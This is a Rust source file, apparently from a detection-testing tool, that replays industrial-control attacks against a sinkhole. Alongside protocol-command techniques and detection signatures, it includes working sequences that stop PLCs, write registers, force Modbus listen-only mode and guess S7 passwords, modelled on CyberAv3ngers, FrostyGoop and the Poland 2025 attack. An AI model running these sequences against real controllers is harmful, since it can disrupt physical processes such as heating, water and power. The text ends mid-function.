// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

//! The controllers' techniques of several connections, or of a protocol of
//! their own.  Four are a protocol's own commands and say nothing of good or
//! bad: T1692.001-ENIP, T1692.001-PCOM, T0846-MODBUS and T0816-MODBUS.  Four
//! are published attacks, each with everything known of it that we can send:
//! T0858-CYBERAV3NGERS, T0836-FROSTYGOOP, T1692.001-FORESCOUT and
//! T0858-POLAND.  T1110.001-S7, password guessing, is Enterprise's.
//!
//! The requests, their order and the time between them are
//! ot_lab.py's, byte for byte (`safety::ics_device::leg_tests`
//! compares them).  A protocol's own technique also reads what it is about to
//! change, puts it back and looks; an attack's puts nothing back.

use super::enip::{self, Enip};
use super::flow::{over_the_guard, run_flow, Call, Flow, Line, Run};
use super::modbus::{
    adu, device_id, exception_text, parse_bits, parse_device_id, parse_words, parse_write, read_request, set_bits,
    strings, write_coil, write_coils, write_register, write_registers, Mb, UNIT,
};
use super::pcom::Pcom;
use super::s7::{error_text, field_text, password, ud_for, Szl, S7};
use super::wire::{cleanup, listed, Kind, Spec, Wire};
use crate::config::TechniqueConfig;
use crate::safety::ics_target::{IcsService, Leg, StateChange, SWEEP_PORTS};
use crate::techniques::{AttackTechnique, CleanupFuture, ExecuteFuture, Matrix, Technique};
use async_trait::async_trait;
use std::time::Duration;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ControllerOp {
    /// T1692.001-ENIP.
    EtherNetIp,
    /// T1692.001-PCOM.
    Pcom,
    /// T0846-MODBUS.
    Discovery,
    /// T0816-MODBUS.
    Restart,
    /// T0858-CYBERAV3NGERS: water plants, November 2023.
    CyberAv3ngers,
    /// T0836-FROSTYGOOP: Lviv's heating, January 2024.
    FrostyGoop,
    /// T1692.001-FORESCOUT: the attack on Forescout's decoy, February 2025.
    Forescout,
    /// T0858-POLAND: December 2025.
    Poland,
    /// T1110.001-S7, an Enterprise technique.
    PasswordGuessing,
}

/// The technique's services and connections.
pub const fn legs(op: ControllerOp) -> &'static [Leg] {
    match op {
        ControllerOp::EtherNetIp => &[Leg { service: IcsService::EtherNetIp, connections: 1 }],
        ControllerOp::Pcom | ControllerOp::CyberAv3ngers => &[Leg { service: IcsService::Pcom, connections: 1 }],
        // The units' (`sweep`), and one for the scans.
        ControllerOp::Discovery => &[Leg { service: IcsService::ModbusTcp, connections: 27 }],
        ControllerOp::Restart => &[Leg { service: IcsService::ModbusTcp, connections: 1 }],
        ControllerOp::FrostyGoop => &[Leg { service: IcsService::ModbusTcp, connections: 4 }],
        // The units', whose last is the coils' too, and one for the coils when
        // the reads fail on that last one (`decoy_coils`).
        ControllerOp::Forescout => &[
            Leg { service: IcsService::ModbusTcp, connections: 27 },
            Leg { service: IcsService::S7comm, connections: 1 },
        ],
        // The sweep's to port 102, which the device takes for one, and the session.
        ControllerOp::Poland => &[Leg { service: IcsService::S7comm, connections: 2 }],
        ControllerOp::PasswordGuessing => &[Leg { service: IcsService::S7comm, connections: GUESSES }],
    }
}

pub struct ControllerFlow {
    pub op: ControllerOp,
}

fn spec_of(op: ControllerOp) -> Spec {
    match op {
        ControllerOp::EtherNetIp => Spec {
            id: "T1692.001-ENIP",
            name: "Unauthorized Message: Command Message (EtherNet/IP)",
            category: "impair_process_control",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Reads and commands a Rockwell controller as its engineering software does, with EtherNet/IP \
                          and CIP on TCP 44818: its identity listed and read, a tag read and written, the controller \
                          stopped, the tag read again, the controller set to run and reset. One connection. The tag \
                          is written back to what it was, and a last read checks it.",
            detection: "CIP Stop (0x07) and Start (0x06) of class 0x8E, Reset (0x05) of the identity object and Write \
                        Tag (0x4D) from a host that is not an engineering workstation; EtherNet/IP ListIdentity from \
                        a new host. The sinkhole answers as a ControlLogix on sinkhole.signalbench.sigre.xyz:44818."
                .to_string(),
            log: "/tmp/signalbench_t1692_001_enip.log",
            plan: "list its identity, register a session, read the identity object, read the tag OTLAB_SP and write 1 \
                   to it, stop the controller, read the tag, run and reset the controller, write the tag back and \
                   read it"
                .to_string(),
            polling: None,
            saves: None,
        },
        ControllerOp::Pcom => Spec {
            id: "T1692.001-PCOM",
            name: "Unauthorized Message: Command Message (PCOM)",
            category: "impair_process_control",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Reads and commands a Unitronics controller as its programming software does, with PCOM on \
                          TCP 20256: its model, unit number and name, ten integers read, one written, the controller \
                          stopped and started. One connection. The integer is written back to what it was, and a \
                          last read checks it.",
            detection: "PCOM stop (CCS), run (CCR) and write (SW) commands on TCP 20256 from a host that is not the \
                        controller's engineering workstation or operator panel. The sinkhole answers as a Unitronics Vision on \
                        sinkhole.signalbench.sigre.xyz:20256."
                .to_string(),
            log: "/tmp/signalbench_t1692_001_pcom.log",
            plan: "send ID, UG and the binary request for the name, read integers MI 0 to 9 (RW), write 1 to MI 0 \
                   (SW), stop (CCS) and start (CCR) the controller, write MI 0 back and read it"
                .to_string(),
            polling: None,
            saves: None,
        },
        ControllerOp::Discovery => Spec {
            id: "T0846-MODBUS",
            name: "Remote System Discovery (Modbus TCP)",
            category: "discovery",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Looks for what answers behind a Modbus address, on TCP 502: register 0 asked of every unit \
                          number from 1 to 254, 20 ms apart, with a new connection every ten; then eight registers \
                          and eight function codes that do not exist, one request each. 27 connections. Nothing is \
                          written.",
            detection: "The same Modbus read sent to one unit number after another, many connections to TCP 502 in a \
                        few seconds, and a run of exceptions 01 and 02. The sinkhole answers as a Modicon M580 on \
                        sinkhole.signalbench.sigre.xyz:502."
                .to_string(),
            log: "/tmp/signalbench_t0846_modbus.log",
            plan: "read holding register 0 of units 1 to 254 (FC 03), then registers 20000 to 20007 and functions 100 \
                   to 107 of unit 1"
                .to_string(),
            polling: None,
            saves: None,
        },
        ControllerOp::Restart => Spec {
            id: "T0816-MODBUS",
            name: "Device Restart/Shutdown (Modbus TCP)",
            category: "inhibit_response_function",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Sends the Modbus requests that restart a device's communications or take it off the line, on \
                          TCP 502: diagnostics 08 to clear its counters, to restart its communications and to force \
                          listen-only mode. Before them it reads the device's identification and server information; \
                          between them it writes coils and registers by all four write functions and asks for eight \
                          registers and eight functions that do not exist. One connection. The coils and registers \
                          are written back to what they were, and a last read checks them.",
            detection: "Modbus function 08 with sub-function 0001 (restart communications), 0004 (force listen-only \
                        mode) or 000A (clear counters) from any host; a run of exceptions 01 and 02. The sinkhole \
                        answers as a Modicon M580 on sinkhole.signalbench.sigre.xyz:502."
                .to_string(),
            log: "/tmp/signalbench_t0816_modbus.log",
            plan: "read coils 0 to 7 and registers 0 and 1, read the device identification and the server information, \
                   clear the counters (08/000A), restart communications (08/0001), write coil 1, register 1, coils 0 \
                   to 7 and registers 0 and 1, ask for registers 20000 to 20007 and functions 100 to 107, force \
                   listen-only mode (08/0004), read register 0, write the coils and registers back and read them"
                .to_string(),
            polling: None,
            saves: None,
        },
        ControllerOp::CyberAv3ngers => Spec {
            id: "T0858-CYBERAV3NGERS",
            name: "Change Operating Mode (CyberAv3ngers)",
            category: "execution",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Simulates the CyberAv3ngers group's attack on Unitronics controllers in water plants, \
                          November 2023, by network traffic: identify the controller over PCOM on TCP 20256, read \
                          its values, write one, stop it and start it. CISA named the port and what was done, not the \
                          commands: these are the protocol's own. One connection; like the attack, it does not put \
                          the value back.",
            detection: "TCP 20256 reached from outside the control network at all; on it the PCOM commands ID, UG, RW, \
                        SW, CCS (stop) and CCR (run) in a few seconds. The sinkhole answers as a Unitronics Vision on \
                        sinkhole.signalbench.sigre.xyz:20256."
                .to_string(),
            log: "/tmp/signalbench_t0858_cyberav3ngers.log",
            plan: "send ID, UG and the binary request for the name, read integers MI 0 to 9 (RW), write 1 to MI 0 \
                   (SW), stop (CCS) and start (CCR) the controller"
                .to_string(),
            polling: None,
            saves: None,
        },
        ControllerOp::FrostyGoop => Spec {
            id: "T0836-FROSTYGOOP",
            name: "Modify Parameter (FrostyGoop)",
            category: "impair_process_control",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Simulates FrostyGoop, the malware that left some 600 apartment buildings in Lviv, Ukraine, \
                          without heating in January 2024, by the Modbus traffic Dragos published of it and with no \
                          malware: two reads and two writes of a heating controller's registers, each in a \
                          connection of its own with transaction 1 and unit 254. The ten values of the last write \
                          were not published: 1 to 10 are ours. Like the malware it puts nothing back.",
            detection: "Modbus to unit 254 with transaction number 1 in every connection, one request each: reads at \
                        53370 and 53760, a write of 0 to register 53882 (FC 06) and of ten registers at 54272 (FC \
                        10). The sinkhole answers on sinkhole.signalbench.sigre.xyz:502."
                .to_string(),
            log: "/tmp/signalbench_t0836_frostygoop.log",
            plan: "in four connections, 1 s apart, send to unit 254: read 5 registers at 53370, read 10 at 53760, \
                   write 0 to 53882, write 10 at 54272"
                .to_string(),
            polling: None,
            saves: None,
        },
        ControllerOp::Forescout => Spec {
            id: "T1692.001-FORESCOUT",
            name: "Unauthorized Message: Command Message (Forescout decoy)",
            category: "impair_process_control",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Repeats the attack that Forescout saw on its decoy controller in February 2025 and \
                          published: on Modbus (TCP 502) an input register, the device identification and a holding \
                          register read, the unit numbers 1 to 254 asked one after another, 100 registers read at 1, \
                          10 and 100, coil 200 switched on, coil 1 off and on; then over S7comm (TCP 102) the \
                          controller's type and operating mode. The functions, transaction numbers, reads and coils \
                          are the attack's; its sweep took seven minutes, this one seconds. 27 connections, one \
                          more when the reads fail; nothing is put back.",
            detection: "Modbus transaction numbers 8448 and 17506, a sweep of the unit numbers with the transaction \
                        number equal to the unit, FC 05 to coils 200 and 1 from a host that is no SCADA master, and \
                        an S7comm client from the same host. The sinkhole answers on \
                        sinkhole.signalbench.sigre.xyz:502 and s7.signalbench.sigre.xyz:102."
                .to_string(),
            log: "/tmp/signalbench_t1692_001_forescout.log",
            plan: "on 502 read input register 0, the device identification and holding register 0, read register 0 of \
                   units 1 to 254, read 100 registers at 1, 10 and 100, write coil 200 on, coil 1 off and coil 1 on; \
                   on 102 read SZL 0x001C and 0x0424"
                .to_string(),
            polling: None,
            saves: None,
        },
        ControllerOp::Poland => Spec {
            id: "T0858-POLAND",
            name: "Change Operating Mode (Poland 2025)",
            category: "execution",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Simulates the attack on Poland's energy sites in December 2025 by the network traffic CERT \
                          Polska described: a sweep of the eight TCP ports it names (102, 502, 11740, 554, 3389, \
                          5900, 80 and 443), opened and closed with nothing sent, then over S7comm the controller's \
                          identity and a PLC STOP. No bytes were published: this is the ordinary S7 STOP. Like the \
                          attack it does not start the controller again.",
            detection: "One host that connects to 102, 502, 11740, 554, 3389, 5900, 80 and 443 of a target within a \
                        second, then an S7comm PLC STOP (job 0x29). The sinkhole answers as an S7-300 on \
                        s7.signalbench.sigre.xyz:102."
                .to_string(),
            log: "/tmp/signalbench_t0858_poland.log",
            plan: "open and close a connection to each of its ports 102, 502, 11740, 554, 3389, 5900, 80 and 443, then \
                   on 102 read SZL 0x001C and send PLC STOP"
                .to_string(),
            polling: None,
            saves: None,
        },
        ControllerOp::PasswordGuessing => Spec {
            id: "T1110.001-S7",
            name: "Brute Force: Password Guessing (S7comm)",
            category: "credential_access",
            legs: legs(op),
            matrix: Matrix::Enterprise,
            description: "Guesses the password of a Siemens S7-300/400 controller as public tools do, on TCP 102: 60 \
                          made-up passwords, one in each connection, 20 ms apart, each hidden the way the protocol \
                          hides it. A controller refuses them one by one. Nothing is changed.",
            detection: "Many short connections to TCP 102 from one host in a few seconds, each with an S7comm password \
                        request (userdata function group 5, subfunction 1) answered with the error 0xD602. The \
                        sinkhole answers as an S7-300 on s7.signalbench.sigre.xyz:102."
                .to_string(),
            log: "/tmp/signalbench_t1110_001_s7.log",
            plan: "send 60 S7comm passwords, one in each connection, 20 ms apart".to_string(),
            polling: None,
            saves: None,
        },
    }
}

#[async_trait]
impl AttackTechnique for ControllerFlow {
    fn info(&self) -> Technique {
        spec_of(self.op).info()
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(run_flow(self, config, dry_run, over_the_guard))
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(cleanup(artifacts))
    }
}

#[async_trait]
impl Flow for ControllerFlow {
    fn spec(&self) -> Spec {
        spec_of(self.op)
    }

    async fn exchange<L: Line>(&self, run: &Run<'_, L>) {
        match self.op {
            ControllerOp::EtherNetIp => {
                run.part(IcsService::EtherNetIp, "controller", rockwell(run)).await;
            }
            ControllerOp::Pcom => {
                run.part(IcsService::Pcom, "controller", unitronics(run, true)).await;
            }
            ControllerOp::CyberAv3ngers => {
                run.part(IcsService::Pcom, "controller", unitronics(run, false)).await;
            }
            ControllerOp::Discovery => {
                run.part(IcsService::ModbusTcp, "units", units(run)).await;
                run.part(IcsService::ModbusTcp, "scans", scans(run)).await;
            }
            ControllerOp::Restart => {
                run.part(IcsService::ModbusTcp, "device", restart(run)).await;
            }
            ControllerOp::FrostyGoop => frostygoop(run).await,
            ControllerOp::Forescout => {
                let mut left = None;
                run.part(IcsService::ModbusTcp, "reads", decoy_reads(run, &mut left)).await;
                run.part(IcsService::ModbusTcp, "coils", decoy_coils(run, left)).await;
                run.part(IcsService::S7comm, "S7", decoy_s7(run)).await;
            }
            ControllerOp::Poland => {
                run.part(IcsService::S7comm, "sweep", port_sweep(run)).await;
                run.part(IcsService::S7comm, "S7", identity_and_stop(run)).await;
            }
            ControllerOp::PasswordGuessing => {
                run.part(IcsService::S7comm, "passwords", guesses(run)).await;
            }
        }
    }
}

/// After most of the requests.
const PAUSE: Duration = Duration::from_millis(500);
/// Between two of a sweep, or two guesses.
const SHORT: Duration = Duration::from_millis(20);

// ---------------------------------------------------------------------------
// EtherNet/IP and CIP
// ---------------------------------------------------------------------------

/// The tag written, a DINT, and what is written to it.
const TAG: &str = "OTLAB_SP";
const WRITTEN: i32 = 1;

/// What a run changed on a controller and has not put back.
#[derive(Default)]
struct Changed<T> {
    /// What the value was before it was written.
    value: Option<T>,
    stopped: bool,
}

impl<T> Changed<T> {
    fn any(&self) -> bool {
        self.value.is_some() || self.stopped
    }
}

/// T1692.001-ENIP.
async fn rockwell<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::EtherNetIp).await?;
    let mut plc = Enip::on(&mut call);
    let mut changed = Changed::default();
    let done = tag_and_mode(run, &mut plc, &mut changed).await;
    let mut back = Ok(());
    if changed.any() {
        back = run.put_back(put_the_tag_back(&mut plc, &changed)).await;
        if back.is_err() {
            run.left(format!("the tag {TAG} and the controller's mode"));
        }
    }
    let done = done?;
    back?;
    plc.unregister().await?;
    call.end().await;
    Ok(format!("{done}; {TAG} put back to {} and read", changed.value.unwrap_or_default()))
}

async fn tag_and_mode<L: Line>(
    run: &Run<'_, L>,
    plc: &mut Enip<'_, '_, L::Conn>,
    changed: &mut Changed<i32>,
) -> Result<String, String> {
    let product = plc.list_identity().await?;
    run.identity(format!("EtherNet/IP {product}"));
    plc.register().await?;
    let again = plc.identity().await?;
    if again != product {
        return Err(format!("ListIdentity names {product}, the identity object {again}"));
    }
    run.pause(PAUSE).await;
    let was = plc.read_dint(TAG).await?;
    run.pause(PAUSE).await;
    run.goes_on()?;
    // An order whose answer is lost may have been carried out.
    changed.value = Some(was);
    let what = format!("CIP Write Tag {TAG} := {WRITTEN}");
    let write = Kind::Change(StateChange::Write);
    plc.cip(write, &what, enip::WRITE_TAG, &enip::tag(TAG), &enip::dint(WRITTEN)).await?;
    run.pause(PAUSE).await;
    run.goes_on()?;
    changed.stopped = true;
    plc.cip(Kind::Change(StateChange::Stop), "CIP Stop the controller", enip::STOP, &enip::MODE, &[]).await?;
    run.pause(PAUSE).await;
    let now = plc.read_dint(TAG).await?;
    if now != WRITTEN {
        return Err(format!("the tag {TAG} reads {now} after {WRITTEN} was written to it"));
    }
    run.pause(PAUSE).await;
    plc.cip(Kind::Change(StateChange::Start), "CIP Start the controller", enip::START, &enip::MODE, &[]).await?;
    changed.stopped = false;
    run.pause(PAUSE).await;
    let reset = Kind::Change(StateChange::Restart);
    plc.cip(reset, "CIP Reset the controller", enip::RESET, &enip::IDENTITY, &[0]).await?;
    run.pause(PAUSE).await;
    Ok(format!(
        "{product} identified; {TAG} read ({was}), written {WRITTEN} and read again with the controller stopped; the \
         controller set to run and reset, each answered"
    ))
}

/// The controller running, if it was not seen to, and the tag as it was.
async fn put_the_tag_back<W: Wire>(plc: &mut Enip<'_, '_, W>, changed: &Changed<i32>) -> Result<(), String> {
    if changed.stopped {
        let start = Kind::Change(StateChange::Start);
        plc.cip(start, "CIP Start the controller", enip::START, &enip::MODE, &[]).await?;
    }
    let Some(was) = changed.value else { return Ok(()) };
    let what = format!("CIP Write Tag {TAG} := {was}, as it was");
    let write = Kind::Change(StateChange::Write);
    plc.cip(write, &what, enip::WRITE_TAG, &enip::tag(TAG), &enip::dint(was)).await?;
    let now = plc.read_dint(TAG).await?;
    if now != was {
        return Err(format!("the tag {TAG} reads {now} after {was} was written back"));
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// PCOM
// ---------------------------------------------------------------------------

/// T1692.001-PCOM (`back`: with what puts the integer back), and
/// T0858-CYBERAV3NGERS.
async fn unitronics<L: Line>(run: &Run<'_, L>, back: bool) -> Result<String, String> {
    let mut call = run.dial(IcsService::Pcom).await?;
    let mut plc = Pcom::on(&mut call);
    let mut changed = Changed::default();
    let done = integer_and_mode(run, &mut plc, &mut changed).await;
    let mut put = Ok(());
    if back && changed.any() {
        put = run.put_back(put_the_integer_back(&mut plc, &changed)).await;
        if put.is_err() {
            run.left("integer MI 0 and the controller's mode");
        }
    }
    let done = done?;
    put?;
    call.end().await;
    let was = changed.value.unwrap_or_default();
    Ok(if back { format!("{done}; MI 0 put back to {was} and read") } else { done })
}

async fn integer_and_mode<L: Line>(
    run: &Run<'_, L>,
    plc: &mut Pcom<'_, '_, L::Conn>,
    changed: &mut Changed<String>,
) -> Result<String, String> {
    let model = plc.ask(Kind::Read, "PCOM ID, identify", "ID").await?;
    run.pause(PAUSE).await;
    let unit = plc.ask(Kind::Read, "PCOM UG, the unit number", "UG").await?;
    run.pause(PAUSE).await;
    let name = plc.name("PCOM binary 0x0C, the controller's name").await?;
    run.identity(format!("Unitronics {model} {name}"));
    run.pause(PAUSE).await;
    let what = "PCOM RW, read integers MI 0 to 9";
    let values = plc.ask(Kind::Read, what, "RW00000A").await?;
    // Four hex digits each.
    let first = values.get(..4).filter(|_| values.len() == 40);
    let first = first.ok_or_else(|| format!("{what}: not ten integers: {values}"))?.to_string();
    run.pause(PAUSE).await;
    run.goes_on()?;
    // An order whose answer is lost may have been carried out.
    changed.value = Some(first.clone());
    plc.ask(Kind::Change(StateChange::Write), "PCOM SW, write 1 to MI 0", "SW0000010001").await?;
    run.pause(PAUSE).await;
    run.goes_on()?;
    changed.stopped = true;
    plc.ask(Kind::Change(StateChange::Stop), "PCOM CCS, stop the controller", "CCS").await?;
    run.pause(PAUSE).await;
    plc.ask(Kind::Change(StateChange::Start), "PCOM CCR, start the controller", "CCR").await?;
    changed.stopped = false;
    run.pause(PAUSE).await;
    Ok(format!(
        "{model} identified, unit {unit}, name {name}; ten integers read (MI 0 is {first} hex), 1 written to MI 0, \
         the controller stopped and started, each answered"
    ))
}

async fn put_the_integer_back<W: Wire>(plc: &mut Pcom<'_, '_, W>, changed: &Changed<String>) -> Result<(), String> {
    if changed.stopped {
        plc.ask(Kind::Change(StateChange::Start), "PCOM CCR, start the controller", "CCR").await?;
    }
    let Some(was) = &changed.value else { return Ok(()) };
    let what = format!("PCOM SW, write {was} to MI 0, as it was");
    plc.ask(Kind::Change(StateChange::Write), &what, &format!("SW000001{was}")).await?;
    let now = plc.ask(Kind::Read, "PCOM RW, read integer MI 0", "RW000001").await?;
    if now != *was {
        return Err(format!("integer MI 0 reads {now} after {was} was written back"));
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// Modbus
// ---------------------------------------------------------------------------

/// One request with transaction number `txn`: its answer.  The attacks'
/// numbers are part of what was published, so nothing here counts them; they
/// start at 1, and a late answer to a lower one is not this one's.
async fn ask<W: Wire>(
    call: &mut Call<'_, W>,
    step: Duration,
    (txn, unit): (u16, u8),
    kind: Kind,
    what: &str,
    pdu: &[u8],
) -> Result<Vec<u8>, String> {
    let (wire, t) = call.session();
    Mb::new(wire, t, step, txn).after(1).ask(kind, unit, what, pdu).await
}

/// `count` holding registers of `unit` from `first`, or the exception.
async fn registers<W: Wire>(
    call: &mut Call<'_, W>,
    step: Duration,
    to: (u16, u8),
    first: u16,
    count: u16,
) -> Result<Result<Vec<u16>, u8>, String> {
    let what = format!("FC 03 read {count} at {first} of unit {}", to.1);
    let answer = ask(call, step, to, Kind::Read, &what, &read_request(0x03, first, count)).await?;
    parse_words(&answer, 0x03, count).map_err(|why| format!("{what}: {why}"))
}

/// A write, confirmed.
async fn write<W: Wire>(
    call: &mut Call<'_, W>,
    step: Duration,
    to: (u16, u8),
    what: &str,
    pdu: &[u8],
) -> Result<(), String> {
    let answer = ask(call, step, to, Kind::Change(StateChange::Write), what, pdu).await?;
    let taken = parse_write(&answer, pdu).map_err(|why| format!("{what}: {why}"))?;
    taken.map_err(|code| format!("{what}: refused, {}", exception_text(code)))
}

/// What was answered, or that `what` was refused.
fn given<T>(answer: Result<T, u8>, what: &str) -> Result<T, String> {
    answer.map_err(|code| format!("{what}: refused, {}", exception_text(code)))
}

/// How the answers of a sweep or a scan divide.
struct Tally {
    first: u16,
    /// Of each number from `first` on, whether it was answered.
    answered: Vec<bool>,
    /// What the others were refused with.
    codes: Vec<u8>,
}

impl Tally {
    fn from(first: u16) -> Tally {
        Tally { first, answered: Vec::new(), codes: Vec::new() }
    }

    fn add<T>(&mut self, answer: &Result<T, u8>) {
        self.answered.push(answer.is_ok());
        self.codes.extend(answer.as_ref().err());
    }

    /// "254 answered (1-254)", "8 refused with exception 02 (...)", or both.
    fn shown(&self) -> String {
        let codes = listed(self.codes.iter().map(|code| exception_text(*code)), ", ");
        let refused = format!("{} refused with {codes}", self.codes.len());
        let answered = self.answered.len() - self.codes.len();
        if answered == 0 {
            return refused;
        }
        let answered = format!("{answered} answered ({})", set_bits("", self.first, &self.answered));
        if self.codes.is_empty() { answered } else { format!("{answered}, {refused}") }
    }
}

/// Register 0 of every unit number, the transaction numbered as the unit, a
/// new connection every ten: `call` for the first nine.  What answered, and
/// the last connection.
async fn sweep<'r, L: Line>(
    run: &'r Run<'_, L>,
    mut call: Call<'r, L::Conn>,
) -> Result<(Tally, Call<'r, L::Conn>), String> {
    let mut tally = Tally::from(1);
    for unit in 1..=254u8 {
        if unit % 10 == 0 {
            call.end().await;
            call = run.dial(IcsService::ModbusTcp).await?;
        }
        let number = u16::from(unit);
        let answer = registers(&mut call, run.params.step, (number, unit), 0, 1).await;
        tally.add(&answer.map_err(|why| format!("{} unit numbers asked, then {why}", number - 1))?);
        run.pause(SHORT).await;
    }
    Ok((tally, call))
}

/// T0846-MODBUS: the units.
async fn units<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let call = run.dial(IcsService::ModbusTcp).await?;
    let (tally, call) = sweep(run, call).await?;
    call.end().await;
    Ok(format!("units 1 to 254 asked for register 0: {}", tally.shown()))
}

/// The registers and the functions asked for that no device has.
const NO_REGISTERS: std::ops::Range<u16> = 20000..20008;
const NO_FUNCTIONS: std::ops::Range<u8> = 100..108;

/// Both scans, of unit 1 with transaction 1.
async fn scan<W: Wire>(call: &mut Call<'_, W>, step: Duration) -> Result<String, String> {
    let mut addresses = Tally::from(NO_REGISTERS.start);
    let mut functions = Tally::from(u16::from(NO_FUNCTIONS.start));
    for register in NO_REGISTERS {
        addresses.add(&registers(call, step, (1, UNIT), register, 1).await?);
    }
    for function in NO_FUNCTIONS {
        let what = format!("function {function}, which does not exist");
        let kind = Kind::Change(StateChange::Other);
        let answer = ask(call, step, (1, UNIT), kind, &what, &[function]).await?;
        let refused = answer.first() == Some(&(function | 0x80));
        let code = answer.get(1).copied().unwrap_or_default();
        functions.add(&if refused { Err(code) } else { Ok(()) });
    }
    Ok(format!(
        "registers 20000 to 20007 asked for: {}; functions 100 to 107: {}",
        addresses.shown(),
        functions.shown()
    ))
}

/// T0846-MODBUS: the registers and the functions.
async fn scans<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::ModbusTcp).await?;
    let found = scan(&mut call, run.params.step).await?;
    call.end().await;
    Ok(found)
}

/// Diagnostics (FC 08) with data 0000.
const fn diagnostics(what: u8) -> [u8; 5] {
    [0x08, 0x00, what, 0x00, 0x00]
}

const CLEAR_COUNTERS: [u8; 5] = diagnostics(0x0A);
const RESTART: [u8; 5] = diagnostics(0x01);
const LISTEN_ONLY: [u8; 5] = diagnostics(0x04);

/// What T0816-MODBUS writes over: coils 0 to 7, registers 0 and 1.
type Image = (Vec<bool>, Vec<u16>);

async fn image<W: Wire>(call: &mut Call<'_, W>, step: Duration, txn: u16) -> Result<Image, String> {
    let what = "FC 01 read coils 0 to 7";
    let answer = ask(call, step, (txn, UNIT), Kind::Read, what, &read_request(0x01, 0, 8)).await?;
    let coils = parse_bits(&answer, 0x01, 8).map_err(|why| format!("{what}: {why}"))?;
    let words = registers(call, step, (txn, UNIT), 0, 2).await?;
    Ok((given(coils, what)?, given(words, "registers 0 and 1")?))
}

/// T0816-MODBUS.
async fn restart<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let step = run.params.step;
    let mut call = run.dial(IcsService::ModbusTcp).await?;
    let was = image(&mut call, step, 1).await?;
    let mut written = false;
    let done = abuses(run, &mut call, &mut written).await;
    let mut back = Ok(());
    if written {
        back = run.put_back(put_the_image_back(&mut call, step, &was)).await;
        if back.is_err() {
            run.left("coils 0 to 7 and registers 0 and 1");
        }
    }
    let done = done?;
    back?;
    call.end().await;
    Ok(format!("{done}; coils 0 to 7 and registers 0 and 1 put back and read, as they were"))
}

/// Every request the public Quickdraw rules name; `written` once the first
/// write goes out.
async fn abuses<L: Line>(run: &Run<'_, L>, call: &mut Call<'_, L::Conn>, written: &mut bool) -> Result<String, String> {
    let step = run.params.step;
    let one = (1, UNIT);
    let what = "FC 2B/0E Read Device Identification";
    let answer = ask(call, step, one, Kind::Read, what, &device_id(0x01, 0x00)).await?;
    let id = given(parse_device_id(&answer).map_err(|why| format!("{what}: {why}"))?, what)?;
    let device = format!("{} {}", id.object(0).unwrap_or("-").trim_end(), id.object(1).unwrap_or("-").trim_end());
    run.identity(format!("Modbus {device}"));
    let what = "FC 11 Report Server ID";
    let answer = ask(call, step, one, Kind::Read, what, &[0x11]).await?;
    let server = match answer.as_slice() {
        [0x11, size, rest @ ..] if usize::from(*size) == rest.len() => strings(rest, 3).join(" "),
        [0x91, code] => return Err(format!("{what}: refused, {}", exception_text(*code))),
        _ => return Err(format!("{what}: not the answer to it: {}", hex::encode(answer))),
    };
    run.pause(PAUSE).await;
    for (what, change, pdu) in [
        ("FC 08/000A clear counters", StateChange::Settings, CLEAR_COUNTERS),
        ("FC 08/0001 restart communications", StateChange::Restart, RESTART),
    ] {
        let answer = ask(call, step, one, Kind::Change(change), what, &pdu).await?;
        match answer.as_slice() {
            // It is repeated by a device that did it.
            same if *same == pdu => {}
            [0x88, code] => return Err(format!("{what}: refused, {}", exception_text(*code))),
            _ => return Err(format!("{what}: not the answer to it: {}", hex::encode(answer))),
        }
        run.pause(PAUSE).await;
    }
    run.goes_on()?;
    *written = true;
    for (what, pdu) in [
        ("FC 05 write coil 1 on", write_coil(1, true)),
        ("FC 06 write 1 to register 1", write_register(1, 1)),
        ("FC 0F write coils 0 to 7 on", write_coils(0, &[true; 8])),
        ("FC 10 write 1 to registers 0 and 1", write_registers(0, &[1, 1])),
    ] {
        write(call, step, one, what, &pdu).await?;
        run.pause(PAUSE).await;
    }
    let scanned = scan(call, step).await?;
    let listen = listen_only(call).await?;
    Ok(format!(
        "{device} identified, server information {server}; counters cleared, communications restarted, four writes, \
         each answered; {scanned}; {listen}"
    ))
}

/// Force listen-only mode, and a read right behind it: a device that obeys
/// answers neither, one that does not says so and answers the read.
async fn listen_only<W: Wire>(call: &mut Call<'_, W>) -> Result<String, String> {
    let what = "FC 08/0004 force listen-only mode";
    call.send(Kind::Change(StateChange::Restart), what, &adu(1, UNIT, &LISTEN_ONLY)).await?;
    let read = "FC 03 read register 0, after it";
    call.send(Kind::Read, read, &adu(2, UNIT, &read_request(0x03, 0, 1))).await?;
    let mut said = "not answered".to_string();
    // Its answer, if there is one, and the read's.
    for _ in 0..2 {
        let head = call.read(7).await.map_err(|why| format!("{what}: {why}: one that obeys is silent too"))?;
        let size = usize::from(u16::from_be_bytes([head[4], head[5]]));
        if head[2..4] != [0, 0] || head[6] != UNIT || !(3..=254).contains(&size) {
            return Err(format!("{what}: not a Modbus answer: {}", hex::encode(head)));
        }
        let answer = call.read(size - 1).await?;
        call.got("Modbus answer", &[&head[..], &answer].concat());
        match (&head[..2], answer.as_slice()) {
            ([0, 1], [0x88, code]) => said = format!("refused with {}", exception_text(*code)),
            ([0, 1], same) if *same == LISTEN_ONLY => said = "answered".to_string(),
            ([0, 2], words) => {
                let words = parse_words(words, 0x03, 1).map_err(|why| format!("{read}: {why}"))?;
                given(words, read)?;
                return Ok(format!("force listen-only mode {said}, and the device still answers a read"));
            }
            _ => return Err(format!("{what}: not the answer to it: {}", hex::encode(answer))),
        }
    }
